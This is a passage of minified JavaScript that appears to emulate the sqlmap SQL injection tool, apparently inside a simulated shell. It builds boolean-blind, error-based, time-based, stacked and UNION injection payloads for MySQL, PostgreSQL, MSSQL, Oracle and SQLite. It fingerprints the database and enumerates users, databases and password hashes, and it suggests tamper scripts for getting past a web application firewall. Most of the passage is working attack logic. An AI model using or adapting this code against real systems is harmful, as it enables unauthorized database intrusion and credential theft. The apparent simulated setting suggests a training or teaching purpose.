extending provided level (${_}) and risk (${x}) values?`)):Xe=null,ct=Xe),Es=0;let Be=await qi(R,Xe,De,fe,pe);if(!Be){S(`${M} does not seem to be injectable`);continue}if(_t.push({p:R,...Be}),w.set(un(R),Be),R!==ie.at(-1)&&!await N(`${M} is vulnerable. Do you want to keep testing the others (if any)?`,"N"))break;R===ie.at(-1)&&await N(`${M} is vulnerable. Do you want to keep testing the others (if any)?`,"N")}if(!_t.length)throw m(`all tested parameters do not appear to be injectable. Try to increase values for '--level'/'--risk' options if you wish to perform more tests.${/[BE]/.test(U)&&!t.technique?"":" Rerun without providing the option '--technique'."} If you suspect that there is some kind of protection mechanism involved (e.g. WAF) maybe you could try to use option '--tamper' (e.g. '--tamper=space2comment')${t["random-agent"]?"":" and/or switch '--random-agent'"}`),Bs(),new Zt;let Wt=_t[0],xo=`---
${_t.map(R=>`Parameter: ${R.p.name} (${R.p.place})
${R.list.map(M=>`    Type: ${Ra[M.k]}
    Title: ${M.title}
    Payload: ${Pi(R,M)}
`).join(`
`)}`).join(`
`)}---
`;if(e.out(`sqlmap ${Rt.length?"resumed":"identified"} the following injection point(s) ${Rt.length?"from stored session":`with a total of ${_t.reduce((R,M)=>R+(M.reqs??0),0)} HTTP(s) requests`}:
${xo}`),_t.length>1){e.out(`there were multiple injection points, please select the one to use for following injections:
`+_t.map((M,pe)=>`[${pe}] place: ${M.p.place}, parameter: ${M.p.name}, type: ${/'/.test(M.pre)?"Single quoted string":"Unescaped numeric"}${pe?"":" (default)"}`).join(`
`)+`
[q] Quit
`);let R=await C(">","","0",{free:!0});if(/^q/i.test(R))throw new zt(0);Wt=_t[+R]??_t[0]}if(ct=X??Wt.dbms??null,ct)for(let R of[Wt])R.dbms=ct;let qn=Hi(Wt);if(!ct){p("testing MySQL");for(let R of["mysql","oracle","postgresql","mssql","sqlite"]){if(R!=="mysql"&&p(`testing ${We[R].name}`),await qn.prove(R)){p(`confirming ${We[R].name}`),ct=R,Wt.dbms=R,w.set(un(Wt.p),Ii(Wt));break}S(`the back-end DBMS is not ${We[R].name}`)}if(!ct)throw m("sqlmap was not able to fingerprint the back-end database management system"),new zt(1)}p(`the back-end DBMS is ${Pn()}`),Y.length&&S("changes made by tampering scripts are not included in shown payload content(s)");let ks=null;if((t.banner||t.all)&&(p("fetching banner"),ks=await qn.scalar(Lt().banner)),ks){Wt.banner=ks;let R=w.get(un(Wt.p));R&&(R.banner=ks)}let dn=yt.headers.get("server")??"",Eo=/Ubuntu/.test(dn)?"Linux Ubuntu":/Debian/.test(dn)?"Linux Debian":/IIS/.test(dn)||/Win/.test(dn)?"Windows":"",ko=Ps(yt).filter(R=>["nginx","Apache","Microsoft-IIS","PHP","ASP_NET","Express","Tomcat","gunicorn","Werkzeug"].includes(R.id)).map(R=>`${{nginx:"Nginx",Apache:"Apache","Microsoft-IIS":"Microsoft IIS",ASP_NET:"ASP.NET"}[R.id]??R.name}${R.version?" "+R.version:""}`);e.out(`${Eo?`web server operating system: ${Eo}
`:""}${ko.length?`web application technology: ${ko.join(", ")}
`:""}back-end DBMS: ${Pn()}${Ui(ct,ks??Wt.banner,Wt)}
${t.banner||t.all?`banner: ${ms(ks)}
`:""}`);let To=[];return await Di(qn),Bs(),It(e,cs),Ie(e,`${cs}/target.txt`,`${G.url} (${a})  # sqlmap ${e.args.join(" ")}
${T?T+`
`:""}`),Ie(e,`${cs}/log`,(e.vfs.tryGet(`${cs}/log`)?.data??"")+`sqlmap identified the following injection point(s):
${xo}back-end DBMS: ${Pn()}
${To.join("")}`),p(`fetched data logged to text files under '${cs}'`),e.sh.note("sqlmap.found",_t.map(R=>R.p.name).join()),0;function ms(R){return R===null?"None":`'${R}'`}function Ii(R){let{p:M,...pe}=R;return pe}function Bs(){let R=Object.entries(I);if(R.length){S(`HTTP error codes detected during run:
${R.map(([M,pe])=>`${M} (${{400:"Bad Request",401:"Unauthorized",403:"Forbidden",404:"Not Found",405:"Method Not Allowed",406:"Not Acceptable",414:"URI Too Long",422:"Unprocessable Entity",429:"Too Many Requests",500:"Internal Server Error",502:"Bad Gateway",503:"Service Unavailable"}[M]??"Error"}) - ${pe} times`).join(", ")}`);for(let M of Object.keys(I))delete I[M]}}function Pi(R,M){let pe=me=>R.p.place==="URI"?R.p.set(me).url:R.p.kind==="json"?R.p.set(me).data??me:R.p.kind==="header"?me:`${R.p.name}=${me}`,fe=R.p.place==="GET"||R.p.place==="POST"||R.p.place==="PUT"||R.p.place==="PATCH"?g.filter(me=>me.place===R.p.place):[];return fe.length>1?fe.map(me=>me===R.p||me.name===R.p.name?`${me.name}=${M.example}`:`${me.name}=${me.value}`).join("&"):pe(M.example)}function Ui(R,M,pe){if(M){let me;if(R==="mssql"&&(me=/SQL Server (\d{4})/.exec(M)))return` ${me[1]}`;if(R==="oracle"&&(me=/(\d+[cg])/.exec(M)))return` ${me[1]}`;if((me=/(\d+)\.\d+/.exec(M))&&R==="postgresql")return"";if(R==="mysql"&&(me=/^(\d+)\./.exec(M)))return` ${+me[1]>=8?"8":">= 5.0.12"}`}let fe=pe.list.find(me=>me.k==="E");return R==="mysql"?fe?" >= 5.1":pe.list.some(me=>"ST".includes(me.k))?" >= 5.0.12":"":""}async function qi(R,M,pe,fe,me){let ge=ae=>{let Ce=Q(),Me=String(c());return ae.replace(/\[S\]/g,Ce).replace(/\[N\]/g,Me)},we=(ae,Ce,Me)=>ae<=_&&Ce<=x||pe&&Me&&Me===M,ke=/^-?\d+(\.\d+)?$/.test(R.value),be=t.prefix!==void 0||t.suffix!==void 0?[[1,t.prefix??"",t.suffix??""]]:Ta.filter(([ae])=>ae<=_),Se=[],Ae=null,Xe="-"+c(),De=Es,Be=`${R.place} parameter '${R.name}'`,Je=(ae,Ce)=>{if(t.code)return{code:t.code};if(t.string)return{str:t.string};if(t["not-string"])return{nstr:t["not-string"]};if(t.regexp)return{re:t.regexp};let Me={ts:ae.status,code:ae.status!==Ce.status?ae.status:void 0},Ne=new Set(vt(ae.text)),Fe=new Set(vt(Ce.text)),ft=st=>new Set([...st].join(`
`).match(/[A-Za-z][A-Za-z ]{1,24}[a-z]/g)??[]),ot=ft(Ne),rt=Ce.text;for(let st of ot)if(!rt.includes(st)&&!ae.full.includes(st)&&st.length<26)return{...Me,str:st};if(Me.code)return Me;for(let st of ft(Fe))if(!ae.text.includes(st)&&!Ce.full.includes(st))return{...Me,nstr:st};return{...Me,t:ae.text,f:Ce.text}},nt=ae=>t.string?ae.page.includes(t.string):t["not-string"]?!ae.page.includes(t["not-string"]):t.regexp?new RegExp(t.regexp).test(ae.page):t.code?ae.status===t.code:null,xt=ae=>nt(ae)??fe(ae),Ge=ae=>ae.code?` (with --code=${ae.code})`:ae.str?` (with --string="${ae.str}")`:ae.nstr?` (with --not-string="${ae.nstr}")`:"",qe=[["AND boolean-based blind - WHERE or HAVING clause",1,1,ae=>` AND ${ae}`,"AND"],["OR boolean-based blind - WHERE or HAVING clause",1,3,ae=>` OR ${ae}`,"OR"],["OR boolean-based blind - WHERE or HAVING clause (NOT)",1,3,ae=>` OR NOT ${ae}`,"ORNOT"],["Boolean-based blind - Parameter replace (original value)",1,1,null,"REPL"],["MySQL RLIKE boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause",2,1,null,"RLIKE","mysql"],["PostgreSQL boolean-based blind - ORDER BY, GROUP BY clause",2,1,null,"ORDPG","postgresql"],["MySQL >= 5.0 boolean-based blind - ORDER BY, GROUP BY clause",2,1,null,"ORDMY","mysql"],["Boolean-based blind - Stacked queries",9,9,null,"X"]];if(U.includes("B"))for(let[ae,Ce,Me,,Ne,Fe]of qe){if(!we(Ce,Me,Fe)||Fe&&M&&Fe!==M||Ne==="X")continue;if(Se.some(ot=>ot.k==="B"))break;if(Ne==="REPL"&&Se.length)continue;p(`testing '${ae}'`);let ft=Ne==="REPL"||Ne.startsWith("ORD")?[[1,"",""]]:be;for(let[,ot,rt]of ft){let st=ge(rt),Mt=As=>Mn(Ne,ot,st,As,R),Jt=c(),Ts=c(),ts=async As=>{let Ao=Mt(As);return Tt(R,Ao.pay,{base:Ao.base})},us=await ts(`${Jt}=${Jt}`),Gs=Ne==="AND"||Ne==="RLIKE"||Ne==="REPL"||Ne.startsWith("ORD");if(Gs?!xt(us):!us.ok)continue;let ds=await ts(`${Jt}=${Ts===Jt?Ts+1:Ts}`);if(!ds.ok||(Gs?xt(ds):ds.text===us.text&&ds.status===us.status)||!Gs&&xt(ds)===null)continue;let Rs=c(),zs=await ts(`${Rs}=${Rs}`),Xs=await ts(`${Rs}=${Rs+7}`);if(!zs.ok||!Xs.ok||(Gs?!xt(zs)||xt(Xs):zs.status!==us.status||Xs.status!==ds.status||bt(zs.text,us.text)<.97||bt(Xs.text,ds.text)<.97||bt(zs.text,Xs.text)>.995))continue;let Dn=Je(us,ds);if(!Gs&&!t.string){let As=await ts(`${Rs}=${Rs} AND ${Jt}=${Jt+1}`);if(As.ok&&Hn(As,Dn))continue}Ae=[ot,st];let Ro=Mt(`${Jt}=${Jt}`);Se.push({k:"B",title:ae,kind:Ne,pre:ot,suf:st,j:Dn,dbms:Fe,example:`${Ro.base??R.value}${Ro.pay}`}),Fe&&(ct??=Fe),p(`${Be} appears to be '${ae}' injectable${Ge(Dn)}`,!0),us.x.keep();break}}if(Se.length&&!M){let ae=Se[0];for(let[Ce,Me]of Object.entries(We)){let Ne=!1;for(let Fe of Me.probe){let ft=async ot=>{let rt=Mn(ae.kind,ae.pre,ae.suf,ot,R),st=await Tt(R,rt.pay,{base:rt.base});return st.ok&&Hn(st,ae.j)};if(await ft(Fe)&&!await ft(`(${Fe}) AND ${c()}=${c()+1e4}`)){Ne=!0;break}}if(Ne){M=Ce,p(`heuristic (extended) test shows that the back-end DBMS could be '${Me.name}' `,!0),X||(await N(`it looks like the back-end DBMS is '${Me.name}'. Do you want to skip test payloads specific for other DBMSes?`)?(_<5||x<3)&&(pe=await N(`for the remaining tests, do you want to include all tests for '${Me.name}' extending provided level (${_}) and risk (${x}) values?`)):M=null),ct=M;break}}}Ae&&(be=[[1,...Ae],...Ae[1].startsWith("--")?[]:[[1,Ae[0],"-- "+Q()]]]);let B=()=>M?[M]:["mysql","postgresql","mssql","oracle","sqlite"];if((Se.length||U.includes("Q"))&&p("testing 'Generic inline queries'"),U.includes("E")){e:for(let ae of B())for(let[Ce,[Me,Ne,Fe]]of We[ae].err.entries())if(we(Ne,1,ae)){p(`testing '${Me}'`);for(let[,ft,ot]of be){let rt=ge(ot),st={k:"E",title:Me,i:Ce,dbms:ae,pre:ft,suf:rt,ds:`q${J.str(3,"bjkpvxz")}q`,de:`q${J.str(3,"bjkpvxz")}q`},Mt=c(),Jt=ae==="mysql"?`(SELECT (ELT(${Mt}=${Mt},1)))`:ae==="mssql"?`(SELECT (CASE WHEN (${Mt}=${Mt}) THEN CHAR(49) ELSE CHAR(48) END))`:`(SELECT (CASE WHEN (${Mt}=${Mt}) THEN 1 ELSE 0 END)${We[ae].from})${ae==="postgresql"?"::text":""}`,Ts=`${ft} AND ${Fe(We[ae].cat(We[ae].str(st.ds),Jt,We[ae].str(st.de)),Mt)}${rt}`,ts=await Tt(R,Ts);if(ts.ok&&ts.page.replace(/\r?\n/g,"").includes(`${st.ds}1${st.de}`)){st.example=R.value+Ts,Se.push(st),Ae??=[ft,rt],M??=ae,ct=ae,p(`${Be} is '${Me}' injectable `,!0),ts.x.keep();break e}}}}Se.some(ae=>ae.k==="E")&&Ae&&(be=[[1,...Ae],...Ae[1].startsWith("--")?[]:[[1,Ae[0],"-- "+Q()]]]);let se=t["time-sec"]??5,oe=null,$e=async()=>{if(oe)return;o>=1&&e.out(`[${n.cyn}${u()}${n.r}] [${n.yel}WARNING${n.r}] time-based comparison requires larger statistical model, please wait`);let ae=[];for(let Ne=0;Ne<20;Ne++){let Fe=await je();Fe.ok&&ae.push(Fe.ms),o>=1&&e.out(".")}o>=1&&e.out(` (done)
`);let Ce=ae.reduce((Ne,Fe)=>Ne+Fe,0)/(ae.length||1),Me=Math.sqrt(ae.reduce((Ne,Fe)=>Ne+(Fe-Ce)**2,0)/(ae.length||1));oe={m:Ce,lim:Math.max(Ce+7*Me,Math.min(se*1e3*.9,Ce+900))}},Te=ae=>(ae.ok||ae.x.error?.code==="timeout")&&ae.ms>oe.lim,Re=async(ae,Ce,Me,Ne)=>{p(`testing '${ae}'`),await $e();for(let[,Fe,ft]of Ne.bounds){let ot=ge(ft),rt=Mt=>Tt(R,Me(Fe,ot,Mt));if(!Te(await rt(se))||Te(await rt(0)))continue;let st=await rt(se);if(Te(st))return Se.push({k:Ne.k,title:ae,dbms:Ce,pre:Fe,suf:ot,or:Ne.or,lim:oe.lim,sec:se,example:R.value+Me(Fe,ot,se)}),Ae??=[Fe,ot],M??=Ce,ct=Ce,p(`${Be} appears to be '${ae}' injectable `,!0),st.x.keep(),!0}return!1},_e=[...new Set(be.map(ae=>ae[1]))];if(U.includes("S"))for(let ae of B()){let Ce=We[ae];if(Ce.stack&&await Re(Ce.stacked,ae,(Me,Ne,Fe)=>`${Me};${Ce.stack(null,Fe)}${Ce.comment}`,{k:"S",bounds:_e.map(Me=>[1,Me,""])}))break}if(U.includes("T"))for(let ae of B()){let Ce=We[ae];if(ae==="mssql"){if(await Re(Ce.time,ae,(Me,Ne,Fe)=>`${Me} WAITFOR DELAY '0:0:${Fe}'--`,{k:"T",bounds:_e.map(Me=>[1,Me,""])}))break;continue}if(!(Ce.heavy&&x<2&&!(pe&&ae===M))&&(await Re(Ce.time,ae,(Me,Ne,Fe)=>`${Me} AND ${Ce.sleep(null,Fe,J)}${Ne}`,{k:"T",bounds:be})||x>=3&&Ce.timeOr&&!Se.length&&await Re(Ce.timeOr,ae,(Me,Ne,Fe)=>`${Me} OR ${Ce.sleep(null,Fe,J)}${Ne}`,{k:"T",or:!0,bounds:be})))break}if(U.includes("U")){let ae=Se.length>0,Ce=/^(\d+)(?:-(\d+))?$/.exec(t["union-cols"]??""),Me=Ce?+Ce[1]:1,Ne=Ce?+(Ce[2]??Ce[1]):ae?20:10,Fe=!0;!ae&&!Ce&&(Fe=await N("it is recommended to perform only basic UNION tests if there is not at least one other (potential) technique found. Do you want to reduce the number of requests?").then(()=>!0));let ft=`Generic UNION query (${t["union-char"]??"NULL"}) - ${Me} to ${Ne} columns`;if(p(`testing '${ft}'`),ae&&p("automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found"),Fe)for(let ot of Ae?[Ae[0]]:[...new Set(be.map(rt=>rt[1]))]){let rt=await Mi(R,ot,Me,ae&&!Ce?50:Ne,M,Xe,Ne);if(rt){let st={k:"U",title:`Generic UNION query (NULL) - ${rt.n} column${rt.n>1?"s":""}`,...rt,pre:ot};rt.dbms&&!M&&(M=rt.dbms,ct=M),Se.push(st),p(`${Be} is '${ft}' injectable`,!0);break}}}if(!Se.length)return null;Se.length===1&&"BT".includes(Se[0].k)&&p(`checking if the injection point on ${Be} is a false positive`);let et="BESTU";return Se.sort((ae,Ce)=>et.indexOf(ae.k)-et.indexOf(Ce.k)),{list:Se,dbms:M??ct,pre:Se[0].pre,reqs:Es-De,neg:Xe,orig:R.value}}function Mn(R,M,pe,fe,me){let ge=(/^[\w.@$=]+$/.test(fe),fe);switch(R){case"OR":return{base:"-"+c(),pay:`${M} OR ${ge}${pe}`};case"ORNOT":return{base:me.value,pay:`${M} OR NOT (${ge})${pe}`};case"RLIKE":return{base:me.value,pay:`${M} RLIKE (SELECT (CASE WHEN (${fe}) THEN ${/^\d+$/.test(me.value)?me.value:We.mysql.str(me.value||"x")} ELSE 0x28 END))${pe}`};case"REPL":return{base:"",pay:`(SELECT (CASE WHEN (${fe}) THEN ${me.value===""?1:me.value} ELSE (SELECT ${c()} UNION SELECT ${c()+9}) END))`};case"ORDPG":return{base:me.value,pay:`,(SELECT (CASE WHEN (${fe}) THEN 1 ELSE 1/(SELECT 0) END))`};case"ORDMY":return{base:me.value,pay:`,(SELECT (CASE WHEN (${fe}) THEN 1 ELSE ${c()}*(SELECT ${c()} FROM INFORMATION_SCHEMA.TABLES) END))`};default:return{base:me.value,pay:`${M} AND ${ge}${pe}`}}}function Hn(R,M){return!R.ok||M.code&&R.status!==M.code||M.ts&&R.status>=500&&M.ts<500||ct&&We[ct].errors.test(R.page)&&!(M.str&&R.page.includes(M.str))?!1:M.str?R.page.includes(M.str):M.nstr?!R.page.includes(M.nstr):M.re?new RegExp(M.re).test(R.page):M.t!==void 0?bt(R.text,M.t)>bt(R.text,M.f):!!M.code}async function Mi(R,M,pe,fe,me,ge,we){let ke="-- "+(me==="mysql"||!me?"-":Q()),be=B=>B.ok&&B.status<400&&!Object.values(We).some(se=>se.errors.test(B.page)),Se=async B=>Tt(R,`${M} ORDER BY ${B}${ke}`),Ae=0,Xe=await Se(1),De=await Se(c()),Be=B=>!be(B)||De.ok&&bt(B.text,De.text)>.98&&B.status===De.status;if(be(Xe)&&Xe.ok&&De.ok&&(!be(De)||Xe.text!==De.text&&bt(Xe.text,De.text)<.98)){p("'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test");let B=1,se=10;for(;se<=200&&!Be(await Se(se));)B=se,se+=10;for(;se-B>1;){let oe=B+se>>1;Be(await Se(oe))?se=oe:B=oe}Ae=B,p(`target URL appears to have ${Ae} column${Ae>1?"s":""} in query`)}let Je=(B,se,oe,$e=ke)=>Tt(R,`${M} UNION ALL SELECT ${B.join(",")}${se}${$e}`,{base:oe}),nt=`q${J.str(3,"bjkpvxz")}q`,xt=`q${J.str(3,"bjkpvxz")}q`,Ge=me?[me]:["mysql","postgresql","mssql","sqlite","oracle"],qe=Ae?[Ae]:[];if(!Ae){let B=[];for(let oe=pe;oe<=Math.min(fe,we??fe);oe++){let $e=await Je(Array(oe).fill("NULL"),me==="oracle"?" FROM DUAL":"",null);$e.ok&&B.push([oe,$e])}let se=B.filter(([,oe])=>be(oe));if(se.length&&se.length<B.length&&se.length<=2)qe.push(...se.map(oe=>oe[0]));else{let oe=new Map;for(let[$e,Te]of B){let Re=`${Te.status}|${Te.text}`;oe.set(Re,[...oe.get(Re)??[],$e])}if(oe.size===2)for(let $e of oe.values())$e.length===1&&qe.push($e[0])}}for(let B of qe)for(let se of Ge){let oe=We[se],$e=Q(10),Te=[...Array(B).keys()];for(let Re of Te){let _e=Array(B).fill("NULL");_e[Re]=oe.cat(oe.str(nt),oe.str($e),oe.str(xt)),(se==="postgresql"||se==="oracle"||se==="sqlite")&&(_e[Re]=`(${_e[Re]})`);for(let et of[ge,null]){let ae=await Je(_e,oe.from,et);if(ae.ok&&ae.page.includes(nt+$e+xt)){ae.x.keep();let Ce=Q(10),Me=[..._e];Me[Re]=_e[Re].replace(oe.str($e),oe.str(Ce));let Ne=await Tt(R,`${M} UNION ALL SELECT ${_e.join(",")}${oe.from} UNION ALL SELECT ${Me.join(",")}${oe.from}${ke}`,{base:et}),Fe=Ne.ok&&Ne.page.includes(nt+$e+xt)&&Ne.page.includes(nt+Ce+xt);return{n:B,pos:Re,full:Fe,ds:nt,de:xt,neg:et,tail:ke,dbms:se,example:`${et??R.value}${M} UNION ALL SELECT ${_e.join(",")}${oe.from}${ke}`}}}}}return null}function Hi(R){let M=R.p,pe=Ge=>R.list.find(qe=>qe.k===Ge),fe=R.cache??={};if(t["fresh-queries"])for(let Ge of Object.keys(fe))delete fe[Ge];let me=()=>R.sep??=J.str(6,"abcdefghijklmnopqrstuvwxyz"),ge=pe("U"),we=pe("E"),ke=pe("B"),be=pe("S"),Se=pe("T"),Ae=(Ge,qe)=>{let B=[],se=Ge.replace(/\u00a0/g," "),oe=0;for(;;){let $e=se.indexOf(qe.ds,oe);if($e<0)break;let Te=se.indexOf(qe.de,$e+qe.ds.length);if(Te<0)break;B.push(se.slice($e+qe.ds.length,Te)),oe=Te+qe.de.length}return B},Xe=async(Ge,qe)=>{let B=Lt(),se=Array(ge.n).fill("NULL");se[ge.pos]=`${B.cat(B.str(ge.ds),Ge,B.str(ge.de))}`;let oe=await Tt(M,`${ge.pre} UNION ALL SELECT ${se.join(",")}${qe}${ge.tail}`,{base:ge.neg});return oe.ok?Ae(oe.page,ge):[]},De=async Ge=>{let qe=Lt(),[,,B,se]=qe.err[we.i],oe="";for(let $e=1;$e<6e4;$e+=se||1e6){let Te=se?qe.sub(Ge,$e,se):Ge,Re=await Tt(M,`${we.pre} AND ${B(qe.cat(qe.str(we.ds),Te,qe.str(we.de)),c())}${we.suf}`),_e=Re.ok?Ae(Re.page,we):[];if(!_e.length)return $e===1?null:oe;if(oe+=_e[0],!se||_e[0].length<se)return oe}return oe},Be=async Ge=>{if(ke){let $e=Mn(ke.kind,ke.pre,ke.suf,Ge,M),Te=await Tt(M,$e.pay,{base:$e.base});return Te.ok&&Hn(Te,ke.j)}let qe=Lt(),B=be??Se,se=B.k==="S"?`${B.pre};${qe.stack(Ge,B.sec)}${qe.comment}`:ct==="mssql"?`${B.pre} IF(${Ge}) WAITFOR DELAY '0:0:${B.sec}'--`:`${B.pre} ${B.or?"OR":"AND"} ${qe.sleep(Ge,B.sec,J)}${B.suf}`;return(await Tt(M,se)).ms>B.lim},Je=async Ge=>{let qe=Lt();ke||O("it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions "),o>=1&&e.out(`[${n.cyn}${u()}${n.r}] [${n.grn}INFO${n.r}] retrieved: `);let B="";for(let se=1;se<=4e3;se++){let oe=_e=>Be(`${qe.ord(Ge,se)}>${_e}`);if(!await oe(0))break;let $e=0,Te=127;if(await oe(127)&&($e=127,Te=12287,await oe(Te)))break;for(;Te-$e>1;){let _e=$e+Te>>1;await oe(_e)?$e=_e:Te=_e}let Re=String.fromCodePoint(Te);B+=Re,o>=1&&e.out(Re===`
`?"\\n":Re)}return o>=1&&e.out(`
`),B===""?null:B},nt=async Ge=>{let qe=Lt(),B="s|"+Ge;if(B in fe)return p(`resumed: ${ms(fe[B])}`),fe[B];let se=qe.wrap(Ge),oe=null;return ge&&(oe=(await Xe(se,qe.from))[0]??null),oe===null&&we&&(oe=await De(se)),oe===null&&(ke||be||Se)&&(oe=await Je(se)),oe!==null&&(fe[B]=oe),oe},xt={on:!1};return{cache:fe,async prove(Ge){let qe=We[Ge];for(let B of qe.probe)if(ke||be||Se&&Se.dbms===Ge){if(await Be(B)&&!await Be(`(${B}) AND 7=8`))return!0}else if(ge){let se=Array(ge.n).fill("NULL");se[ge.pos]=`${qe.cat(qe.str(ge.ds),`(CASE WHEN (${B}) THEN ${qe.str("1")} ELSE ${qe.str("0")} END)`,qe.str(ge.de))}`;let oe=await Tt(M,`${ge.pre} UNION ALL SELECT ${se.join(",")}${qe.from}${ge.tail}`,{base:ge.neg});if(oe.ok&&Ae(oe.page,ge)[0]==="1")return!0}return!1},truth:async Ge=>ke?Be(Ge):await nt(`(SELECT (CASE WHEN (${Ge}) THEN ${Lt().str("1")} ELSE ${Lt().str("0")} END)${Lt().from})`)==="1",async scalar(Ge){let qe=/^\(?\s*SELECT\b/i.test(Ge)||!Lt().from?Ge:`(SELECT ${Ge}${Lt().from})`;return nt(/^SELECT\b/i.test(qe)?`(${qe})`:qe)},fast:!!(ge||we),full:!!ge?.full,async rows(Ge,qe,B,{start:se=1,stop:oe=1/0,what:$e="entries",tell:Te=!0}={}){let Re=Lt(),_e=`r|${Ge}|${qe}|${se}|${oe}`;if(fe[_e])return fe[_e];let et=null;if(ge?.full){let ae=await Xe(Re.cat(...Ge.flatMap((Ce,Me)=>Me?[Re.str(me()),Re.wrap(Ce)]:[Re.wrap(Ce)])),` FROM ${qe}`);ae.length&&(et=ae.map(Ce=>Ce.split(me())),et=et.slice(se-1,oe))}if(!et){let ae=await nt(`(SELECT ${ct==="mysql"||ct==="sqlite"?"COUNT(*)":ct==="postgresql"?"COUNT(*)::text":"COUNT(*)"} FROM ${qe})`);if(ae===null||!/^\d+$/.test(ae.trim()))return null;et=[];let Ce=[];for(let Me=se-1;Me<Math.min(+ae,oe);Me++){let Ne;if(ge||we){let Fe=`(${Re.row(Re.cat(...Ge.flatMap((ot,rt)=>rt?[Re.str(me()),Re.wrap(ot)]:[Re.wrap(ot)])),qe,Me,B)})`,ft=ge?(await Xe(ct==="postgresql"?`${Fe}::text`:Fe,Re.from))[0]??(we?await De(Fe):null):await De(ct==="postgresql"?`${Fe}::text`:Fe);ft!=null&&(Ne=ft.split(me())),Ne&&Te&&!xt.on&&p(`retrieved: ${Ne.map(ot=>`'${ot}'`).join(",")}`)}if(!Ne){Ne=[];for(let Fe of Ge)Ne.push(await Je(Re.wrap(`(${Re.row(Fe,qe,Me,B)})`))??"")}Ce.push(Ne),et.push(Ne)}}return fe[_e]=et,et}}}async function Di(R){let M=Lt(),pe=ct,fe=B=>{e.out(B),To.push(B)},me=(B,se)=>{let oe=B.map((Te,Re)=>Math.max(Te.length,...se.map(_e=>String(_e[Re]).length))),$e=`+${oe.map(Te=>"-".repeat(Te+2)).join("+")}+
`;return`${$e}${B.length&&B[0]!==""?`| ${B.map((Te,Re)=>Te.padEnd(oe[Re])).join(" | ")} |
${$e}`:""}${se.map(Te=>`| ${Te.map((Re,_e)=>String(Re).padEnd(oe[_e])).join(" | ")} |
`).join("")}${$e}`},ge=B=>B===" "||B===null||B===void 0?"NULL":B===""?"<blank>":String(B).replace(/\r?\n/g,"\\n"),we=B=>S(`on ${M.name} ${B}`),ke=pe==="postgresql",be=([B,se])=>[["x"],`(SELECT DISTINCT ${B} AS x FROM ${se})${pe==="oracle"?"":" AS q"}`,"x"],Se=async()=>R.curDb??=pe==="sqlite"?"SQLite_masterdb":await R.scalar(M.db),Ae=async()=>{if(!M.dbs)return S(`on ${M.name} it is not possible to enumerate databases (use only '--tables')`),["<current>"];ke&&O("schema names are going to be used on PostgreSQL for enumeration as the counterpart to database names on other DBMSes"),pe==="oracle"&&O("schema names are going to be used on Oracle for enumeration as the counterpart to database names on other DBMSes"),p(`fetching database ${ke||pe==="oracle"?"(schema) ":""}names`);let B=await R.rows(...be(M.dbs));return B?[...new Set(B.map(se=>se[0]))].sort():null},Xe=async B=>{let[se,oe,$e]=M.tables(B),Te=$e?`${$e}+CHAR(46)+${se}`:se,Re=await R.rows([Te],oe,Te,{tell:!R.full});return Re?[...new Set(Re.map(_e=>_e[0].replace(/^dbo\./i,"")))].filter(_e=>!(pe==="sqlite"&&/^sqlite_/.test(_e))).sort():null},De=async(B,se)=>{if(pe==="sqlite"){let Re=await R.scalar(`SELECT sql FROM sqlite_master WHERE tbl_name=${M.str(se)} LIMIT 1`),_e=/\(([\s\S]*)\)/.exec(Re??"");return _e?_e[1].split(/,(?![^(]*\))/).map(et=>et.trim()).filter(et=>!/^(PRIMARY|FOREIGN|UNIQUE|CHECK|CONSTRAINT)\b/i.test(et)).map(et=>{let ae=/^["`[]?([\w ]+?)["`\]]?(?:\s+(\w+(?:\([\d, ]+\))?))?(?:\s|$)/.exec(et);return[ae?.[1]??et,ae?.[2]??""]}):null}let[oe,$e]=M.columns(B,se),Te=await R.rows(oe,$e,oe[0],{tell:!R.full});return Te?Te.map(Re=>[Re[0],Re[1]??""]):null},Be=async B=>t.D?t.D.split(",").map(se=>se.trim()).map(se=>pe==="oracle"?se.toUpperCase():se):pe==="sqlite"?["<current>"]:(O(`missing database parameter. sqlmap is going to use the current database to enumerate ${B}`),p("fetching current database"),[await Se()]),Je=B=>B==="<current>"?"<current>":B;if(t["current-user"]||t.all)if(p("fetching current user"),!M.user)we("it is not possible to enumerate the current user");else{let B=await R.scalar(M.user);fe(`current user: ${ms(B)}
`),e.sh.note("sqlmap.user",B??"")}if(t["current-db"]||t.all)if(p("fetching current database"),!M.db)we("it is not possible to get handle of the current database");else{ke&&S("on PostgreSQL you'll need to use schema names for enumeration as the counterpart to database names on other DBMSes");let B=await Se();fe(`current database${ke?" (equivalent to schema on PostgreSQL)":pe==="oracle"?" (equivalent to schema on Oracle)":""}: ${ms(B)}
`)}if((t.hostname||t.all)&&(p("fetching server hostname"),M.host?fe(`hostname: ${ms(await R.scalar(M.host))}
`):we("it is not possible to enumerate the hostname")),t["is-dba"]||t.all)if(p("testing if current user is DBA"),!M.dba)we("the current user has all privileges");else{let B="";pe==="mysql"&&(p("fetching current user"),B=await R.scalar(M.user)??""),fe(`current user is DBA: ${await R.truth(M.dba(B))?"True":"False"}
`)}if(t.users||t.all)if(p("fetching database users"),!M.users)we("it is not possible to enumerate the users");else{let B=await R.rows(...be(M.users),{tell:!R.full});if(!B?.length)m("unable to retrieve the database users");else{let se=[...new Set(B.map(oe=>oe[0]))].sort();fe(`database management system users [${se.length}]:
${se.map(oe=>`[*] ${oe}`).join(`
`)}

`)}}if(t.passwords){p("fetching database users password hashes");let B=M.pw?await R.rows(M.pw.slice(0,2),M.pw[2],M.pw[0]):null;B?.length?fe(`database management system users password hashes:
${B.map(([se,oe])=>`[*] ${se} [1]:
    password hash: ${ge(oe)}`).join(`
`)}

`):m(`unable to retrieve the password hashes for the database users${M.pw?" (probably because the DBMS current user has no read privileges over the relevant system database table(s))":""}`)}if(t.dbs||t.all){let B=await Ae();B?M.dbs&&(fe(`available databases [${B.length}]:
${B.map(se=>`[*] ${se}`).join(`
`)}

